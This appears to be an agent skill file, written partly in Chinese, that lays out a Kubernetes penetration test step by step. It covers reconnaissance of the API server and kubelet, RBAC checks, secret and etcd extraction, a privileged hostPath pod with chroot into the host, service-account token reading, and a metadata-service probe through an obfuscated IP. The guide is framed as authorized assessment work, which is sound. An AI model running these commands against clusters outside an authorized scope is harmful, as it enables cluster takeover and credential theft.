---
name: performing-kubernetes-penetration-testing
description: 模拟攻击者手法评估 K8s 集群：API server/kubelet/RBAC/密钥/横向。
domain: cybersecurity
subdomain: container-security
tags:
- containers
- kubernetes
- security
- penetration-testing
- offensive-security
version: '1.0'
author: mahipal
license: Apache-2.0
platforms: [linux, macos]
nist_csf:
- PR.PS-01
- PR.IR-01
- ID.AM-08
- DE.CM-01
mitre_attack:
- T1610
- T1611
- T1609
- T1525
metadata:
  hermes:
    unattended: confirm
---
# Performing Kubernetes Penetration Testing

> 原始 description（2026-12-16 六段契约迁移压缩至 ≤60 字符，原文保留）：Evaluates Kubernetes cluster security by actively simulating attacker techniques against the API server, kubelet, etcd, pods, RBAC, network policy, and secrets, using kube-hunter, Kubescape, peirates, and manual kubectl exploitation to find paths to cluster compromise. Use for an authorized penetration test or hands-on validation that controls actually stop an attacker. Keywords: kube-hunter, Kubescape, peirates, kubelet 10250, anonymous auth, token theft, lateral movement, cluster takeover. Do not use for a configuration-only compliance audit - use performing-kubernetes-cis-benchmark-with-kube-bench.


## Overview

Kubernetes penetration testing systematically evaluates cluster security by simulating attacker techniques against the API server, kubelet, etcd, pods, RBAC, network policies, and secrets. Using tools like kube-hunter, Kubescape, peirates, and manual kubectl exploitation, testers identify misconfigurations that could lead to cluster compromise.


## When to Use

- When conducting security assessments that involve performing kubernetes penetration testing
- When following incident response procedures for related security events
- When performing scheduled security testing or auditing activities
- When validating security controls through hands-on testing

## Prerequisites

- Authorized penetration testing engagement
- Kubernetes cluster access (various levels for different test scenarios)
- kube-hunter, kubescape, kube-bench installed
- kubectl configured
- Network access to cluster components

## How to Run

```bash
CLUSTER="target-cluster.example.com"   # 已授权目标
# 1) 外部暴露面（无凭据）
nmap -sV -p 443,6443,8443,2379,10250,10255,30000-32767 "$CLUSTER"
# 2) 匿名 API 与 kubelet 判别
curl --max-time 10 -sk "https://$CLUSTER:6443/api/v1/namespaces"
curl --max-time 10 -sk "https://<node-ip>:10250/pods"
# 3) 自动化扫描
kube-hunter --remote "$CLUSTER" --report json --log output.json
# 4) 拿到凭据后按 Procedure Step 5-8 做 RBAC/secret/pod/网络策略测试
```

## Core Concepts

### Kubernetes Attack Surface

| Component | Port | Attack Vectors |
|-----------|------|---------------|
| API Server | 6443 | Auth bypass, RBAC abuse, anonymous access |
| Kubelet | 10250/10255 | Unauthenticated access, command execution |
| etcd | 2379/2380 | Unauthenticated read, secret extraction |
| Dashboard | 8443 | Default credentials, token theft |
| NodePort Services | 30000-32767 | Service exposure, application exploits |
| CoreDNS | 53 | DNS spoofing, zone transfer |

### MITRE ATT&CK for Kubernetes

| Phase | Techniques |
|-------|-----------|
| Initial Access | Exposed Dashboard, Kubeconfig theft, Application exploit |
| Execution | exec into container, CronJob, deploy privileged pod |
| Persistence | Backdoor container, mutating webhook, static pod |
| Privilege Escalation | Privileged container, node access, RBAC abuse |
| Defense Evasion | Pod name mimicry, namespace hiding, log deletion |
| Credential Access | Secret extraction, service account token theft |
| Lateral Movement | Container escape, cluster internal services |

## Procedure

### Step 1: External Reconnaissance

```bash
# Discover Kubernetes services
nmap -sV -p 443,6443,8443,2379,10250,10255,30000-32767 target-cluster.com

# Check for exposed API server
curl --max-time 10 -k https://target-cluster.com:6443/api
curl --max-time 10 -k https://target-cluster.com:6443/version

# Check anonymous authentication
curl --max-time 10 -k https://target-cluster.com:6443/api/v1/namespaces

# Check for exposed kubelet
curl --max-time 10 -k https://node-ip:10250/pods
curl --max-time 10 http://node-ip:10255/pods  # Read-only kubelet
```

### Step 2: Automated Scanning with kube-hunter

```bash
# Install kube-hunter
pip install kube-hunter

# Remote scan
kube-hunter --remote target-cluster.com

# Internal network scan (from within cluster)
kube-hunter --internal

# Pod scan (from within a pod)
kube-hunter --pod

# Generate report
kube-hunter --remote target-cluster.com --report json --log output.json
```

### Step 3: CIS Benchmark Assessment with kube-bench

```bash
# Run kube-bench on master node
kube-bench run --targets master

# Run on worker node
kube-bench run --targets node

# Check specific sections
kube-bench run --targets master --check 1.2.1,1.2.2,1.2.3

# JSON output
kube-bench run --json > kube-bench-results.json

# Run as Kubernetes job
kubectl apply -f https://raw.githubusercontent.com/aquasecurity/kube-bench/main/job.yaml
kubectl logs -l app=kube-bench
```

### Step 4: Framework Compliance with Kubescape

```bash
# Install kubescape
curl --max-time 120 -s https://raw.githubusercontent.com/kubescape/kubescape/master/install.sh | /bin/bash

# Scan against NSA/CISA hardening guide
kubescape scan framework nsa

# Scan against MITRE ATT&CK
kubescape scan framework mitre

# Scan against CIS Kubernetes Benchmark
kubescape scan framework cis-v1.23-t1.0.1

# Scan specific namespace
kubescape scan framework nsa --namespace production

# JSON output
kubescape scan framework nsa --format json --output kubescape-report.json
```

### Step 5: RBAC Exploitation Testing

```bash
# Check current permissions
kubectl auth can-i --list

# Check specific high-value permissions
kubectl auth can-i create pods
kubectl auth can-i create pods --subresource=exec
kubectl auth can-i get secrets
kubectl auth can-i create clusterrolebindings
kubectl auth can-i '*' '*'  # cluster-admin check

# Enumerate service account tokens
kubectl get serviceaccounts -A
kubectl get secrets -A -o json | jq '.items[] | select(.type=="kubernetes.io/service-account-token") | {name: .metadata.name, namespace: .metadata.namespace}'

# Check for overly permissive roles
kubectl get clusterrolebindings -o json | jq '.items[] | select(.subjects[]?.name=="system:anonymous" or .subjects[]?.name=="system:unauthenticated")'

# Test service account impersonation
kubectl --as=system:serviceaccount:default:default get pods
```

### Step 6: Secret Extraction Testing

```bash
# List all secrets
kubectl get secrets -A

# Extract specific secret
kubectl get secret db-credentials -o jsonpath='{.data.password}' | base64 -d

# Check for secrets in environment variables
kubectl get pods -A -o json | jq '.items[].spec.containers[].env[]? | select(.valueFrom.secretKeyRef)'

# Check for secrets in mounted volumes
kubectl get pods -A -o json | jq '.items[].spec.volumes[]? | select(.secret)'

# Search etcd directly (if accessible)
ETCDCTL_API=3 etcdctl --endpoints=https://etcd-ip:2379 \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  get /registry/secrets --prefix --keys-only
```

### Step 7: Pod Exploitation

```bash
# Deploy test pod with elevated privileges
cat <<EOF | kubectl apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: pentest-pod
  namespace: default
spec:
  hostNetwork: true
  hostPID: true
  containers:
  - name: pentest
    image: ubuntu:22.04
    command: ["sleep", "infinity"]
    securityContext:
      privileged: true
    volumeMounts:
    - name: host-root
      mountPath: /host
  volumes:
  - name: host-root
    hostPath:
      path: /
EOF

# Exec into pod
kubectl exec -it pentest-pod -- bash

# From inside privileged pod - access host filesystem
chroot /host

# From inside any pod - check internal services
curl --max-time 10 -k https://kubernetes.default.svc/api/v1/namespaces
cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

### Step 8: Network Policy Testing

```bash
# Check for network policies
kubectl get networkpolicies -A

# Test pod-to-pod communication (should be blocked by policies)
kubectl run test-netpol --image=busybox --restart=Never -- wget -qO- --timeout=2 http://target-service.namespace.svc

# Test egress to external services
kubectl run test-egress --image=busybox --restart=Never -- wget -qO- --timeout=2 http://example.com

# Test access to metadata service (cloud environments)
kubectl run test-metadata --image=busybox --restart=Never -- wget -qO- --timeout=2 http://0xa9.0xfe.0xa9.0xfe/latest/meta-data/
```

## Pitfalls

- kube-hunter 主动扫描会在节点上产生真实负载、个别检查可能触发组件重启：生产集群先与运维对齐窗口，必要时以 `--pod` 模式从内部单点执行。
- 匿名 API 返回 200 ≠ 拥有权限：要看 `/api/v1/namespaces` 是否真的返回非空 items；空列表说明 anonymous role 只有 discovery 权。
- kubelet 10255 read-only 端口在新版本默认关闭：404/拒绝不代表 10250 认证绕过不存在，两个端口分别验证。
- 部署 privileged pod 是强侵入动作：仅在授权 scope 内、专用测试 namespace 执行，结束必须删除（见 Verification 清理项）。
- etcd 2379 无证书返回 403 是正常加固，不要当成"服务暴露"；只有能列 `/registry/secrets` 键时才算 finding。
- `kubectl --as=...` 是 RBAC 模拟而非真实利用：用于验证权限矩阵，不能替代实际 token 的操作验证。

## Verification

- 匿名访问判定：`/api/v1/namespaces` 返回真实命名空间列表（items 非空且含业务命名空间名）——空 200 或仅 `kind: Status` 不算。
- kubelet 暴露判定：10250 `/pods` 返回真实 pod 清单 JSON（含 `metadata.name` 与容器字段）；401/403 = 已加固。
- RBAC 提权判定：`kubectl auth can-i` 返回 yes 且对应真实操作（如在测试 namespace 创建 pod）成功执行。
- secret 暴露判定：`base64 -d` 解出的值非空且能对应 pod 内挂载/env 引用；仅 secret 对象存在不算。
- 网络策略判定：netpol 测试 pod 对目标 service 的 wget 超时/拒绝 = 策略生效；能取到响应 = 策略缺失。
- 清理验证：pentest-pod 与 test-* pod 删除后 `kubectl get pods` 不再列出；未清理的提权资产按 finding 处理。

复核命令：

```bash
# Verify kube-hunter findings
kube-hunter --remote $CLUSTER_IP --report json

# Cross-validate with Kubescape
kubescape scan framework nsa --format json

# Check remediation effectiveness
kube-bench run --targets master,node --json

# Clean up pentest resources
kubectl delete pod pentest-pod
kubectl delete pod test-netpol test-egress test-metadata
```

## References

- [kube-hunter - Kubernetes Penetration Testing](https://github.com/aquasecurity/kube-hunter)
- [Kubescape - Kubernetes Security Platform](https://github.com/kubescape/kubescape)
- [kube-bench - CIS Benchmark](https://github.com/aquasecurity/kube-bench)
- [MITRE ATT&CK Containers Matrix](https://attack.mitre.org/matrices/enterprise/containers/)
- [Kubernetes Threat Matrix - Microsoft](https://microsoft.github.io/Threat-Matrix-for-Kubernetes/)
